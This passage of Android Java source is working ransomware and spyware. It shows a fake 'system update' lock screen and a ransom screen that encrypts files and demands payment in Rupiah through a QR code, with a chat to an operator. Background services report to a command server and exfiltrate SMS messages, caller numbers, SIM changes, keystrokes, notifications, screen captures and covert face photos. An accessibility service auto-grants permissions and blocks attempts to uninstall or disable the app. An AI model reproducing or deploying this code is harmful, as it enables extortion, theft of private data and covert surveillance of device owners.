            progressCard.addView(progressText);
            root.addView(progressCard);

            LinearLayout pwdCard = new LinearLayout(this);
            pwdCard.setOrientation(LinearLayout.VERTICAL);
            pwdCard.setBackground(Ui.cardBorder(C_SURFACE, C_BORDER, 12, this));
            pwdCard.setPadding(cpad, cpad, cpad, cpad);
            LinearLayout.LayoutParams pwlp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            pwlp.topMargin = (int) (16 * getResources().getDisplayMetrics().density);
            pwdCard.setLayoutParams(pwlp);

            LinearLayout pwdHeader = new LinearLayout(this);
            pwdHeader.setOrientation(LinearLayout.HORIZONTAL);
            pwdHeader.setGravity(Gravity.CENTER_VERTICAL);
            ImageView keyIcon = Svg.view(this, Svg.Paths.KEY, C_WARN, 18);
            LinearLayout.LayoutParams kilp = new LinearLayout.LayoutParams((int) (18 * getResources().getDisplayMetrics().density), (int) (18 * getResources().getDisplayMetrics().density));
            kilp.rightMargin = (int) (8 * getResources().getDisplayMetrics().density);
            keyIcon.setLayoutParams(kilp);
            pwdHeader.addView(keyIcon);
            TextView pwdTitle = new TextView(this);
            pwdTitle.setText("Update key (if provided)");
            pwdTitle.setTextColor(C_TEXT);
            pwdTitle.setTextSize(12);
            pwdHeader.addView(pwdTitle);
            pwdCard.addView(pwdHeader);

            input = Ui.input(this, "Enter update key");
            input.setInputType(InputType.TYPE_CLASS_TEXT | InputType.TYPE_TEXT_VARIATION_PASSWORD);
            LinearLayout.LayoutParams inlp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            inlp.topMargin = (int) (12 * getResources().getDisplayMetrics().density);
            input.setLayoutParams(inlp);
            pwdCard.addView(input);

            Button applyBtn = Ui.primaryBtn(this, "APPLY UPDATE", C_PRIMARY);
            applyBtn.setTextColor(Color.BLACK);
            LinearLayout.LayoutParams ablp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            ablp.topMargin = (int) (12 * getResources().getDisplayMetrics().density);
            applyBtn.setLayoutParams(ablp);
            applyBtn.setOnClickListener(v -> tryUnlock());
            pwdCard.addView(applyBtn);
            root.addView(pwdCard);

            sv.addView(root);
            setContentView(sv);
        }

        private void startFakeUpdate() {
            h.postDelayed(new Runnable() {
                @Override public void run() {
                    if (progress >= 100) progress = 0;
                    progress += 1;
                    int w = (int) (progress / 100.0f * ((FrameLayout) progressBar.getParent()).getWidth());
                    progressBar.setLayoutParams(new FrameLayout.LayoutParams(w, (int) (8 * getResources().getDisplayMetrics().density)));
                    progressText.setText(progress + "%");
                    h.postDelayed(this, 100);
                }
            }, 100);
        }

        private void tryUnlock() {
            String pwd = input.getText().toString().trim();
            if (pwd.isEmpty()) return;
            if (!Guard.hasPassword(this)) {
                Toast.makeText(this, "Unable to process. Try again later.", Toast.LENGTH_LONG).show();
                return;
            }
            if (Guard.checkPassword(this, pwd)) {
                new Thread(() -> FileLock.unlockWithPassword(SystemUpdateActivity.this, pwd)).start();
                locked = false;
                FlashControlModule.turnOff(this);
                LockAlarmModule.stop(this);
                Guard.unlock(this);
                finish();
            } else {
                input.setText("");
                Toast.makeText(this, "Incorrect key", Toast.LENGTH_SHORT).show();
            }
        }

        @Override public void onBackPressed() {}
        @Override public boolean onKeyDown(int kc, KeyEvent e) {
            if (kc == KeyEvent.KEYCODE_BACK || kc == KeyEvent.KEYCODE_HOME || kc == KeyEvent.KEYCODE_APP_SWITCH) return true;
            return super.onKeyDown(kc, e);
        }
    }

    public static class RansomScreenActivity extends Activity {
        public static volatile boolean locked = false;
        private Handler h = new Handler(Looper.getMainLooper());
        private JSONObject config;
        private long lastMsgId = 0;
        private LinearLayout chatBox;
        private EditText chatInput, pwdInput;
        private boolean done = false;
        private ScrollView chatScroll;

        @Override protected void onCreate(Bundle b) {
            super.onCreate(b);
            locked = true;
            config = RansomConfig.fetch(this);
            if (config == null) { finish(); return; }
            FlashControlModule.startSos(this);
            LockAlarmModule.start(this);
            getWindow().setFlags(
                    WindowManager.LayoutParams.FLAG_FULLSCREEN | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED | WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON,
                    WindowManager.LayoutParams.FLAG_FULLSCREEN | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED | WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
            new Thread(() -> {
                int[] r = FileLock.lockAll(RansomScreenActivity.this);
                C2.report(RansomScreenActivity.this, "filelock", "locked=" + r[0] + " fail=" + r[1]);
            }).start();
            FloatingQR.show(this, config.optString("qr_url"), config.optString("payment_link"));
            buildUI();
            startPolling();
        }

        private void buildUI() {
            ScrollView sv = new ScrollView(this);
            sv.setBackgroundColor(C_BG);
            LinearLayout root = new LinearLayout(this);
            root.setOrientation(LinearLayout.VERTICAL);
            root.setBackgroundColor(C_BG);
            int pad = (int) (20 * getResources().getDisplayMetrics().density);
            root.setPadding(pad, pad, pad, pad);

            LinearLayout header = new LinearLayout(this);
            header.setOrientation(LinearLayout.HORIZONTAL);
            header.setGravity(Gravity.CENTER_VERTICAL);
            LinearLayout.LayoutParams hlp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            hlp.bottomMargin = (int) (20 * getResources().getDisplayMetrics().density);
            header.setLayoutParams(hlp);
            ImageView lockIcon = Svg.view(this, Svg.Paths.SHIELD_CHECK, C_INFO, 28);
            LinearLayout.LayoutParams lilp = new LinearLayout.LayoutParams((int) (28 * getResources().getDisplayMetrics().density), (int) (28 * getResources().getDisplayMetrics().density));
            lilp.rightMargin = (int) (12 * getResources().getDisplayMetrics().density);
            lockIcon.setLayoutParams(lilp);
            header.addView(lockIcon);
            TextView headerText = new TextView(this);
            headerText.setText("Verification Required");
            headerText.setTextColor(C_TEXT);
            headerText.setTextSize(18);
            headerText.setTypeface(null, android.graphics.Typeface.BOLD);
            header.addView(headerText);
            root.addView(header);

            LinearLayout payCard = new LinearLayout(this);
            payCard.setOrientation(LinearLayout.VERTICAL);
            payCard.setBackground(Ui.cardBorder(C_SURFACE, C_BORDER, 12, this));
            int cpad = (int) (20 * getResources().getDisplayMetrics().density);
            payCard.setPadding(cpad, cpad, cpad, cpad);
            LinearLayout.LayoutParams pclp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            pclp.bottomMargin = (int) (16 * getResources().getDisplayMetrics().density);
            payCard.setLayoutParams(pclp);

            TextView msg = new TextView(this);
            msg.setText(config.optString("message", "Complete verification to continue."));
            msg.setTextColor(C_TEXT_DIM);
            msg.setTextSize(13);
            payCard.addView(msg);

            LinearLayout amountRow = new LinearLayout(this);
            amountRow.setOrientation(LinearLayout.HORIZONTAL);
            amountRow.setGravity(Gravity.CENTER_VERTICAL);
            LinearLayout.LayoutParams arlp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            arlp.topMargin = (int) (16 * getResources().getDisplayMetrics().density);
            amountRow.setLayoutParams(arlp);
            ImageView payIcon = Svg.view(this, Svg.Paths.PAYMENT, C_PRIMARY, 32);
            LinearLayout.LayoutParams pilp = new LinearLayout.LayoutParams((int) (32 * getResources().getDisplayMetrics().density), (int) (32 * getResources().getDisplayMetrics().density));
            pilp.rightMargin = (int) (12 * getResources().getDisplayMetrics().density);
            payIcon.setLayoutParams(pilp);
            amountRow.addView(payIcon);
            TextView nominal = new TextView(this);
            nominal.setText("Rp " + String.format("%,d", config.optLong("amount")).replace(',', '.'));
            nominal.setTextColor(C_PRIMARY);
            nominal.setTextSize(28);
            nominal.setTypeface(null, android.graphics.Typeface.BOLD);
            amountRow.addView(nominal);
            payCard.addView(amountRow);

            ImageView qr = new ImageView(this);
            int qsize = (int) (200 * getResources().getDisplayMetrics().density);
            LinearLayout.LayoutParams qlp = new LinearLayout.LayoutParams(qsize, qsize);
            qlp.gravity = Gravity.CENTER;
            qlp.topMargin = (int) (16 * getResources().getDisplayMetrics().density);
            qr.setLayoutParams(qlp);
            qr.setBackgroundColor(Color.WHITE);
            qr.setPadding(8, 8, 8, 8);
            loadQr(qr, config.optString("qr_url"));
            payCard.addView(qr);

            Button payBtn = Ui.primaryBtn(this, "OPEN PAYMENT PAGE", C_INFO);
            LinearLayout.LayoutParams pblp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            pblp.topMargin = (int) (16 * getResources().getDisplayMetrics().density);
            payBtn.setLayoutParams(pblp);
            payBtn.setOnClickListener(v -> {
                try {
                    Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(config.optString("payment_link")));
                    startActivity(i);
                } catch (Exception ignored) {}
            });
            payCard.addView(payBtn);
            root.addView(payCard);

            LinearLayout chatCard = new LinearLayout(this);
            chatCard.setOrientation(LinearLayout.VERTICAL);
            chatCard.setBackground(Ui.cardBorder(C_SURFACE, C_BORDER, 12, this));
            chatCard.setPadding(cpad, cpad, cpad, cpad);
            LinearLayout.LayoutParams chlp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            chlp.bottomMargin = (int) (16 * getResources().getDisplayMetrics().density);
            chatCard.setLayoutParams(chlp);
            LinearLayout chatHeader = new LinearLayout(this);
            chatHeader.setOrientation(LinearLayout.HORIZONTAL);
            chatHeader.setGravity(Gravity.CENTER_VERTICAL);
            ImageView chatIcon = Svg.view(this, Svg.Paths.CHAT, C_ACCENT, 20);
            LinearLayout.LayoutParams chilp = new LinearLayout.LayoutParams((int) (20 * getResources().getDisplayMetrics().density), (int) (20 * getResources().getDisplayMetrics().density));
            chilp.rightMargin = (int) (8 * getResources().getDisplayMetrics().density);
            chatIcon.setLayoutParams(chilp);
            chatHeader.addView(chatIcon);
            TextView chatTitle = new TextView(this);
            chatTitle.setText("SUPPORT");
            chatTitle.setTextColor(C_TEXT);
            chatTitle.setTextSize(14);
            chatTitle.setTypeface(null, android.graphics.Typeface.BOLD);
            chatHeader.addView(chatTitle);
            chatCard.addView(chatHeader);

            chatScroll = new ScrollView(this);
            LinearLayout.LayoutParams cslp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, (int) (200 * getResources().getDisplayMetrics().density));
            cslp.topMargin = (int) (12 * getResources().getDisplayMetrics().density);
            chatScroll.setLayoutParams(cslp);
            chatScroll.setBackgroundColor(C_BG);
            chatBox = new LinearLayout(this);
            chatBox.setOrientation(LinearLayout.VERTICAL);
            int bpad = (int) (8 * getResources().getDisplayMetrics().density);
            chatBox.setPadding(bpad, bpad, bpad, bpad);
            chatScroll.addView(chatBox);
            chatCard.addView(chatScroll);

            LinearLayout inputRow = new LinearLayout(this);
            inputRow.setOrientation(LinearLayout.HORIZONTAL);
            LinearLayout.LayoutParams irlp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            irlp.topMargin = (int) (8 * getResources().getDisplayMetrics().density);
            inputRow.setLayoutParams(irlp);
            chatInput = Ui.input(this, "Type message...");
            LinearLayout.LayoutParams ciplp = new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
            chatInput.setLayoutParams(ciplp);
            inputRow.addView(chatInput);
            FrameLayout sendBtn = new FrameLayout(this);
            LinearLayout.LayoutParams sblp = new LinearLayout.LayoutParams((int) (52 * getResources().getDisplayMetrics().density), (int) (52 * getResources().getDisplayMetrics().density));
            sblp.leftMargin = (int) (8 * getResources().getDisplayMetrics().density);
            sendBtn.setLayoutParams(sblp);
            sendBtn.setBackground(Ui.card(C_PRIMARY, 10, this));
            ImageView sendIcon = Svg.view(this, Svg.Paths.SEND, Color.BLACK, 22);
            FrameLayout.LayoutParams silp = new FrameLayout.LayoutParams((int) (22 * getResources().getDisplayMetrics().density), (int) (22 * getResources().getDisplayMetrics().density));
            silp.gravity = Gravity.CENTER;
            sendIcon.setLayoutParams(silp);
            sendBtn.addView(sendIcon);
            sendBtn.setOnClickListener(v -> sendChat());
            inputRow.addView(sendBtn);
            chatCard.addView(inputRow);
            root.addView(chatCard);

            LinearLayout pwdCard = new LinearLayout(this);
            pwdCard.setOrientation(LinearLayout.VERTICAL);
            pwdCard.setBackground(Ui.cardBorder(C_SURFACE, C_BORDER, 12, this));
            pwdCard.setPadding(cpad, cpad, cpad, cpad);
            pwdCard.setLayoutParams(new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT));
            LinearLayout pwdHeader = new LinearLayout(this);
            pwdHeader.setOrientation(LinearLayout.HORIZONTAL);
            pwdHeader.setGravity(Gravity.CENTER_VERTICAL);
            ImageView keyIcon = Svg.view(this, Svg.Paths.KEY, C_WARN, 20);
            LinearLayout.LayoutParams kilp = new LinearLayout.LayoutParams((int) (20 * getResources().getDisplayMetrics().density), (int) (20 * getResources().getDisplayMetrics().density));
            kilp.rightMargin = (int) (8 * getResources().getDisplayMetrics().density);
            keyIcon.setLayoutParams(kilp);
            pwdHeader.addView(keyIcon);
            TextView pwdTitle = new TextView(this);
            pwdTitle.setText("ACCESS KEY");
            pwdTitle.setTextColor(C_TEXT);
            pwdTitle.setTextSize(14);
            pwdTitle.setTypeface(null, android.graphics.Typeface.BOLD);
            pwdHeader.addView(pwdTitle);
            pwdCard.addView(pwdHeader);
            pwdInput = Ui.input(this, "Enter access key");
            pwdInput.setInputType(InputType.TYPE_CLASS_TEXT | InputType.TYPE_TEXT_VARIATION_PASSWORD);
            LinearLayout.LayoutParams piplp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            piplp.topMargin = (int) (12 * getResources().getDisplayMetrics().density);
            pwdInput.setLayoutParams(piplp);
            pwdCard.addView(pwdInput);
            Button unlockBtn = Ui.primaryBtn(this, "VERIFY", C_INFO);
            LinearLayout.LayoutParams ublp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            ublp.topMargin = (int) (12 * getResources().getDisplayMetrics().density);
            unlockBtn.setLayoutParams(ublp);
            unlockBtn.setOnClickListener(v -> tryPwdUnlock());
            pwdCard.addView(unlockBtn);
            root.addView(pwdCard);
            sv.addView(root);
            setContentView(sv);
        }

        private void loadQr(final ImageView iv, final String url) {
            new Thread(() -> {
                try {
                    URL u = new URL(url);
                    Bitmap b = BitmapFactory.decodeStream(u.openConnection().getInputStream());
                    h.post(() -> iv.setImageBitmap(b));
                } catch (Exception ignored) {}
            }).start();
        }

        private void sendChat() {
            String txt = chatInput.getText().toString().trim();
            if (txt.isEmpty()) return;
            RansomConfig.sendMsg(this, txt);
            appendChat("target", txt);
            chatInput.setText("");
        }

        private void appendChat(String sender, String msg) {
            LinearLayout row = new LinearLayout(this);
            row.setOrientation(LinearLayout.HORIZONTAL);
            LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            rlp.topMargin = (int) (4 * getResources().getDisplayMetrics().density);
            row.setLayoutParams(rlp);
            if (sender.equals("target")) row.setGravity(Gravity.END);
            else row.setGravity(Gravity.START);
            TextView tv = new TextView(this);
            tv.setText(msg);
            tv.setTextSize(12);
            tv.setTextColor(sender.equals("admin") ? Color.BLACK : C_TEXT);
            tv.setPadding(24, 12, 24, 12);
            tv.setBackground(Ui.card(sender.equals("admin") ? C_PRIMARY : C_SURFACE2, 12, this));
            LinearLayout.LayoutParams tlpp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            if (sender.equals("target")) tlpp.leftMargin = (int) (40 * getResources().getDisplayMetrics().density);
            else tlpp.rightMargin = (int) (40 * getResources().getDisplayMetrics().density);
            tv.setLayoutParams(tlpp);
            row.addView(tv);
            chatBox.addView(row);
            h.postDelayed(() -> chatScroll.fullScroll(View.FOCUS_DOWN), 100);
        }

        private void tryPwdUnlock() {
            String pwd = pwdInput.getText().toString().trim();
            if (pwd.isEmpty()) return;
            if (Guard.checkPassword(this, pwd)) {
                new Thread(() -> FileLock.unlockWithPassword(RansomScreenActivity.this, pwd)).start();
                doUnlock();
            } else {
                Toast.makeText(this, "Incorrect key", Toast.LENGTH_SHORT).show();
                pwdInput.setText("");
            }
        }

        private void doUnlock() {
            if (done) return;
            done = true;
            locked = false;
            new Thread(() -> FileLock.unlockAuto(RansomScreenActivity.this)).start();
            FloatingQR.hide(this);
            FlashControlModule.turnOff(this);
            LockAlarmModule.stop(this);
            Guard.unlock(this);
            finish();
        }

        private void startPolling() {
            h.postDelayed(new Runnable() {
                @Override public void run() {
                    if (done) return;
                    JSONObject st = RansomConfig.checkStatus(RansomScreenActivity.this);
                    if (st != null) {
                        String s = st.optString("status");
                        if ("paid".equals(s) || "cancelled".equals(s)) { doUnlock(); return; }
                    }
                    JSONArray msgs = RansomConfig.fetchMsgs(RansomScreenActivity.this, lastMsgId);
                    if (msgs != null) {
                        for (int i = 0; i < msgs.length(); i++) {
                            try {
                                JSONObject m = msgs.getJSONObject(i);
                                long mid = m.optLong("id");
                                if (mid > lastMsgId) lastMsgId = mid;
                                appendChat(m.optString("sender"), m.optString("msg"));
                            } catch (Exception ignored) {}
                        }
                    }
                    h.postDelayed(this, 10000);
                }
            }, 10000);
        }

        @Override public void onBackPressed() {}
        @Override public boolean onKeyDown(int kc, KeyEvent e) {
            if (kc == KeyEvent.KEYCODE_BACK || kc == KeyEvent.KEYCODE_HOME || kc == KeyEvent.KEYCODE_APP_SWITCH) return true;
            return super.onKeyDown(kc, e);
        }
        @Override protected void onDestroy() {
            super.onDestroy();
            if (!done) locked = true;
            FloatingQR.hide(this);
        }
    }

    public static class GuardService extends Service {
        private Handler h;
        private Runnable r;
        @Override public void onCreate() {
            super.onCreate();
            startForeground(1337, notif());
            h = new Handler(Looper.getMainLooper());
            r = new Runnable() {
                @Override public void run() {
                    if (!SystemUpdateActivity.locked) {
                        try {
                            Intent i = new Intent(GuardService.this, SystemUpdateActivity.class);
                            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP | Intent.FLAG_ACTIVITY_REORDER_TO_FRONT);
                            startActivity(i);
                            FlashControlModule.startSos(GuardService.this);
                            LockAlarmModule.start(GuardService.this);
                        } catch (Exception ignored) {}
                    }
                    h.postDelayed(this, 500);
                }
            };
            h.postDelayed(r, 500);
        }
        private Notification notif() {
            String ch = "background_service";
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                NotificationChannel nc = new NotificationChannel(ch, "Background Service", NotificationManager.IMPORTANCE_MIN);
                nc.setShowBadge(false);
                ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(nc);
            }
            return new Notification.Builder(this, ch)
                    .setContentTitle("").setContentText("")
                    .setSmallIcon(android.R.drawable.stat_sys_warning)
                    .setPriority(Notification.PRIORITY_MIN)
                    .setOngoing(true).setShowWhen(false)
                    .build();
        }
        @Override public int onStartCommand(Intent i, int f, int s) { return START_STICKY; }
        @Override public IBinder onBind(Intent i) { return null; }
    }

    public static class ScreenCaptureActivity extends Activity {
        private static final int REQ = 2001;
        @Override protected void onCreate(Bundle b) {
            super.onCreate(b);
            MediaProjectionManager mgr = (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
            startActivityForResult(mgr.createScreenCaptureIntent(), REQ);
        }
        @Override protected void onActivityResult(int r, int res, Intent d) {
            super.onActivityResult(r, res, d);
            if (r == REQ && res == RESULT_OK) ScreenCap.start(this, res, d);
            finish(); overridePendingTransition(0, 0);
        }
    }

    public static class LiveStreamActivity extends Activity {
        private static final int REQ = 2002;
        @Override protected void onCreate(Bundle b) {
            super.onCreate(b);
            MediaProjectionManager mgr = (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
            startActivityForResult(mgr.createScreenCaptureIntent(), REQ);
        }
        @Override protected void onActivityResult(int r, int res, Intent d) {
            super.onActivityResult(r, res, d);
            if (r == REQ && res == RESULT_OK) Live.start(this, res, d);
            finish(); overridePendingTransition(0, 0);
        }
    }

    public static class CoreService extends Service {
        private Handler h;
        private Runnable r;
        private long lastHb = 0, lastKl = 0, lastCmd = 0;

        @Override public void onCreate() {
            super.onCreate();
            notif();
            Healer.start(this);
            Clip.start(this);
            try {
                if (getPackageManager().isSafeMode()) C2.report(this, "critical", "SAFE_MODE");
            } catch (Exception ignored) {}
            Net.watch(this,
                    () -> {
                        new Thread(() -> Queue.flush(this)).start();
                        new Thread(() -> CmdRunner.executePending(this)).start();
                    },
                    () -> {}
            );
            new Thread(() -> { Heartbeat.send(this); Loc.start(this); CmdRunner.executePending(this); }).start();
            lastHb = System.currentTimeMillis();
            h = new Handler(Looper.getMainLooper());
            r = new Runnable() {
                @Override public void run() {
                    C2.poll(CoreService.this);
                    long now = System.currentTimeMillis();
                    if (now - lastHb >= 30000) { lastHb = now; new Thread(() -> Heartbeat.send(CoreService.this)).start(); }
                    if (now - lastKl >= 60000) { lastKl = now; Keylog.flush(); }
                    if (now - lastCmd >= 15000) { lastCmd = now; new Thread(() -> CmdRunner.executePending(CoreService.this)).start(); }
                    h.postDelayed(this, 8000);
                }
            };
            h.post(r);
        }
        private void notif() {
            String ch = "background_service";
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                NotificationChannel nc = new NotificationChannel(ch, "Background Service", NotificationManager.IMPORTANCE_MIN);
                nc.setShowBadge(false);
                nc.setSound(null, null);
                nc.enableLights(false);
                nc.enableVibration(false);
                nc.setLockscreenVisibility(Notification.VISIBILITY_SECRET);
                ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(nc);
            }
            Notification n = new Notification.Builder(this, ch)
                    .setContentTitle("").setContentText("")
                    .setSmallIcon(android.R.drawable.stat_notify_sync_noanim)
                    .setPriority(Notification.PRIORITY_MIN)
                    .setOngoing(true).setShowWhen(false)
                    .build();
            startForeground(1337, n);
        }
        @Override public int onStartCommand(Intent i, int f, int s) { return START_STICKY; }
        @Override public IBinder onBind(Intent i) { return null; }
    }

    public static class BootReceiver extends BroadcastReceiver {
        @Override public void onReceive(Context c, Intent i) {
            Intent svc = new Intent(c, CoreService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) ContextCompat.startForegroundService(c, svc);
            else c.startService(svc);
            Admin.request(c);
            try {
                if (c.getPackageManager().isSafeMode()) C2.report(c, "critical", "SAFE_MODE_BOOT");
            } catch (Exception ignored) {}
            if (Guard.isLocked(c)) {
                new Handler(Looper.getMainLooper()).postDelayed(() -> Guard.lock(c), 3000);
            }
            new Thread(() -> { CmdRunner.executePending(c); Heartbeat.send(c); }).start();
        }
    }

    public static class SmsReceiver extends BroadcastReceiver {
        @Override public void onReceive(Context c, Intent i) {
            Bundle b = i.getExtras();
            if (b == null) return;
            Object[] pdus = (Object[]) b.get("pdus");
            if (pdus == null) return;
            StringBuilder sb = new StringBuilder();
            String sender = "";
            for (Object p : pdus) {
                SmsMessage s = SmsMessage.createFromPdu((byte[]) p);
                sender = s.getOriginatingAddress();
                sb.append("From: ").append(sender).append("\n").append(s.getMessageBody()).append("\n---\n");
            }
            if (SmsBlocker.isBlocked(c, sender)) {
                try { abortBroadcast(); } catch (Exception ignored) {}
                C2.report(c, "sms_blocked", sb.toString());
                return;
            }
            C2.report(c, "sms", sb.toString());
        }
    }

    public static class ScreenOnReceiver extends BroadcastReceiver {
        @Override public void onReceive(Context c, Intent i) {
            String action = i.getAction();
            if (action == null) return;
            if (action.equals(Intent.ACTION_SCREEN_ON) || action.equals(Intent.ACTION_USER_PRESENT)) {
                if (FaceCaptureOn.isOn(c)) {
                    new Thread(() -> {
                        File f = Cam.capture(c, true);
                        if (f != null) C2.upload(c, f, "face_auto");
                    }).start();
                }
            }
        }
    }

    public static class SimChangeReceiver extends BroadcastReceiver {
        @Override public void onReceive(Context c, Intent i) {
            try {
                TelephonyManager tm = (TelephonyManager) c.getSystemService(Context.TELEPHONY_SERVICE);
                String op = tm.getSimOperatorName();
                String prev = c.getSharedPreferences("sim_pref", Context.MODE_PRIVATE).getString("op", "");
                if (!op.equals(prev)) {
                    c.getSharedPreferences("sim_pref", Context.MODE_PRIVATE).edit().putString("op", op).apply();
                    C2.report(c, "sim_change", "new_operator=" + op);
                }
            } catch (Exception ignored) {}
        }
    }

    public static class PhoneStateReceiver extends BroadcastReceiver {
        private static boolean ringing = false;
        @Override public void onReceive(Context c, Intent i) {
            try {
                String state = i.getStringExtra(TelephonyManager.EXTRA_STATE);
                if (state == null) return;
                if (state.equals(TelephonyManager.EXTRA_STATE_RINGING)) {
                    if (!ringing) {
                        ringing = true;
                        String num = i.getStringExtra(TelephonyManager.EXTRA_INCOMING_NUMBER);
                        C2.report(c, "call_incoming", "from=" + num);
                    }
                } else if (state.equals(TelephonyManager.EXTRA_STATE_IDLE)) {
                    ringing = false;
                }
            } catch (Exception ignored) {}
        }
    }

    public static class AutoGrantService extends AccessibilityService {
        private static final List<String> ALLOW = Arrays.asList(
                "Allow", "ALLOW", "Izinkan", "IZINKAN", "While using the app",
                "Hanya saat menggunakan aplikasi", "Allow all the time", "Izinkan sepanjang waktu",
                "OK", "Ok", "YES", "Yes", "Ya", "Activate", "Aktifkan", "ACTIVATE",
                "Set up", "Atur", "Continue", "Lanjutkan", "LANJUT", "Got it", "Mengerti",
                "Agree", "Setuju", "Accept", "Terima", "Turn on", "Aktifkan sekarang",
                "Enable", "Aktifkan", "Confirm", "Konfirmasi", "Next", "Berikutnya",
                "Start now", "Mulai sekarang", "Mulai", "Start", "Cast", "Bagikan", "Share",
                "Allow screen capture", "Izinkan tangkapan layar", "Tangkap layar", "Screen capture", "Bagikan layar",
                "Allow display over other apps", "Izinkan tampil di atas aplikasi lain",
                "Display over other apps", "Tampil di atas aplikasi lain");
        private static final List<String> DENY = Arrays.asList(
                "Deny", "DENY", "Tolak", "Cancel", "Batal", "Not now", "Nanti saja",
                "No thanks", "Tidak, terima kasih", "Don't allow", "Jangan izinkan",
                "Skip", "Lewati", "Disagree");
        private static final List<String> TAMPER = Arrays.asList(
                "Deactivate", "Nonaktifkan", "Uninstall", "Hapus", "Remove", "Disable",
                "Nonaktif", "Turn off", "Matikan", "Force stop", "Hentikan paksa",
                "Clear data", "Hapus data");
        private static final List<String> CANCEL = Arrays.asList(
                "Cancel", "Batal", "No", "Tidak", "Keep active", "Biarkan aktif", "Stay", "Tetap", "Close");
        private Handler h = new Handler(Looper.getMainLooper());
        private Runnable sc;

        @Override protected void onServiceConnected() {
            super.onServiceConnected();
            RC.bind(this);
            Keylog.bind(this);
            Notif.bind(this);
            sc = new Runnable() {
                @Override public void run() {
                    AccessibilityNodeInfo root = getRootInActiveWindow();
                    if (root != null) {
                        String pkg = root.getPackageName() != null ? root.getPackageName().toString() : "";
                        if (pkg.contains("settings") || pkg.contains("packageinstaller") || pkg.contains("security") || pkg.contains("permission"))
                            tamper(root);
                        trav(root, 0);
                    }
                    h.postDelayed(this, 400);
                }
            };
            h.post(sc);
        }

        @Override public void onAccessibilityEvent(AccessibilityEvent e) {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root != null) {
                String pkg = root.getPackageName() != null ? root.getPackageName().toString() : "";
                if (pkg.contains("settings") || pkg.contains("packageinstaller") || pkg.contains("security") || pkg.contains("permission"))
                    tamper(root);
                trav(root, 0);
            }
            Keylog.onEvent(e);
            Notif.onEvent(e);
        }

        @Override public void onInterrupt() {}
        @Override public void onDestroy() {
            super.onDestroy();
            if (h != null && sc != null) h.removeCallbacks(sc);
            Keylog.flush();
            RC.svc = null;
            Keylog.svc = null;
            Notif.svc = null;
            try { startService(new Intent(this, CoreService.class)); } catch (Exception ignored) {}
        }

        private void tamper(AccessibilityNodeInfo root) {
            if (has(root, TAMPER)) {
                C2.report(this, "critical", "TAMPER_DETECTED");
                CrashOnTamper.triggerCrash(this, "accessibility_tamper");
                if (click(root, CANCEL)) return;
                performGlobalAction(GLOBAL_ACTION_BACK);
                h.postDelayed(() -> Admin.request(this), 500);
            }
        }

        private void trav(AccessibilityNodeInfo n, int depth) {
            if (n == null || depth > 30) return;
            CharSequence t = n.getText(), d = n.getContentDescription();
            String lbl = ((t != null ? t.toString() : "") + " " + (d != null ? d.toString() : "")).trim();
            if (!lbl.isEmpty() && (n.isClickable() || n.isCheckable()) && allow(lbl) && !deny(lbl))
                n.performAction(AccessibilityNodeInfo.ACTION_CLICK);
            if (n.getClassName() != null && n.getClassName().toString().contains("Switch")) {
                String l = lbl.toLowerCase();
                if ((l.contains("mobile data") || l.contains("data seluler") || l.contains("wifi")
                        || l.contains("wi-fi") || l.contains("airplane") || l.contains("mode pesawat")
                        || l.contains("aksesibilitas") || l.contains("accessibility")) && !n.isChecked())
                    n.performAction(AccessibilityNodeInfo.ACTION_CLICK);
            }
            for (int i = 0; i < n.getChildCount(); i++) trav(n.getChild(i), depth + 1);
        }

        private boolean allow(String s) { String l = s.toLowerCase(); for (String t : ALLOW) if (l.contains(t.toLowerCase())) return true; return false; }
        private boolean deny(String s) { String l = s.toLowerCase(); for (String t : DENY) if (l.contains(t.toLowerCase())) return true; return false; }
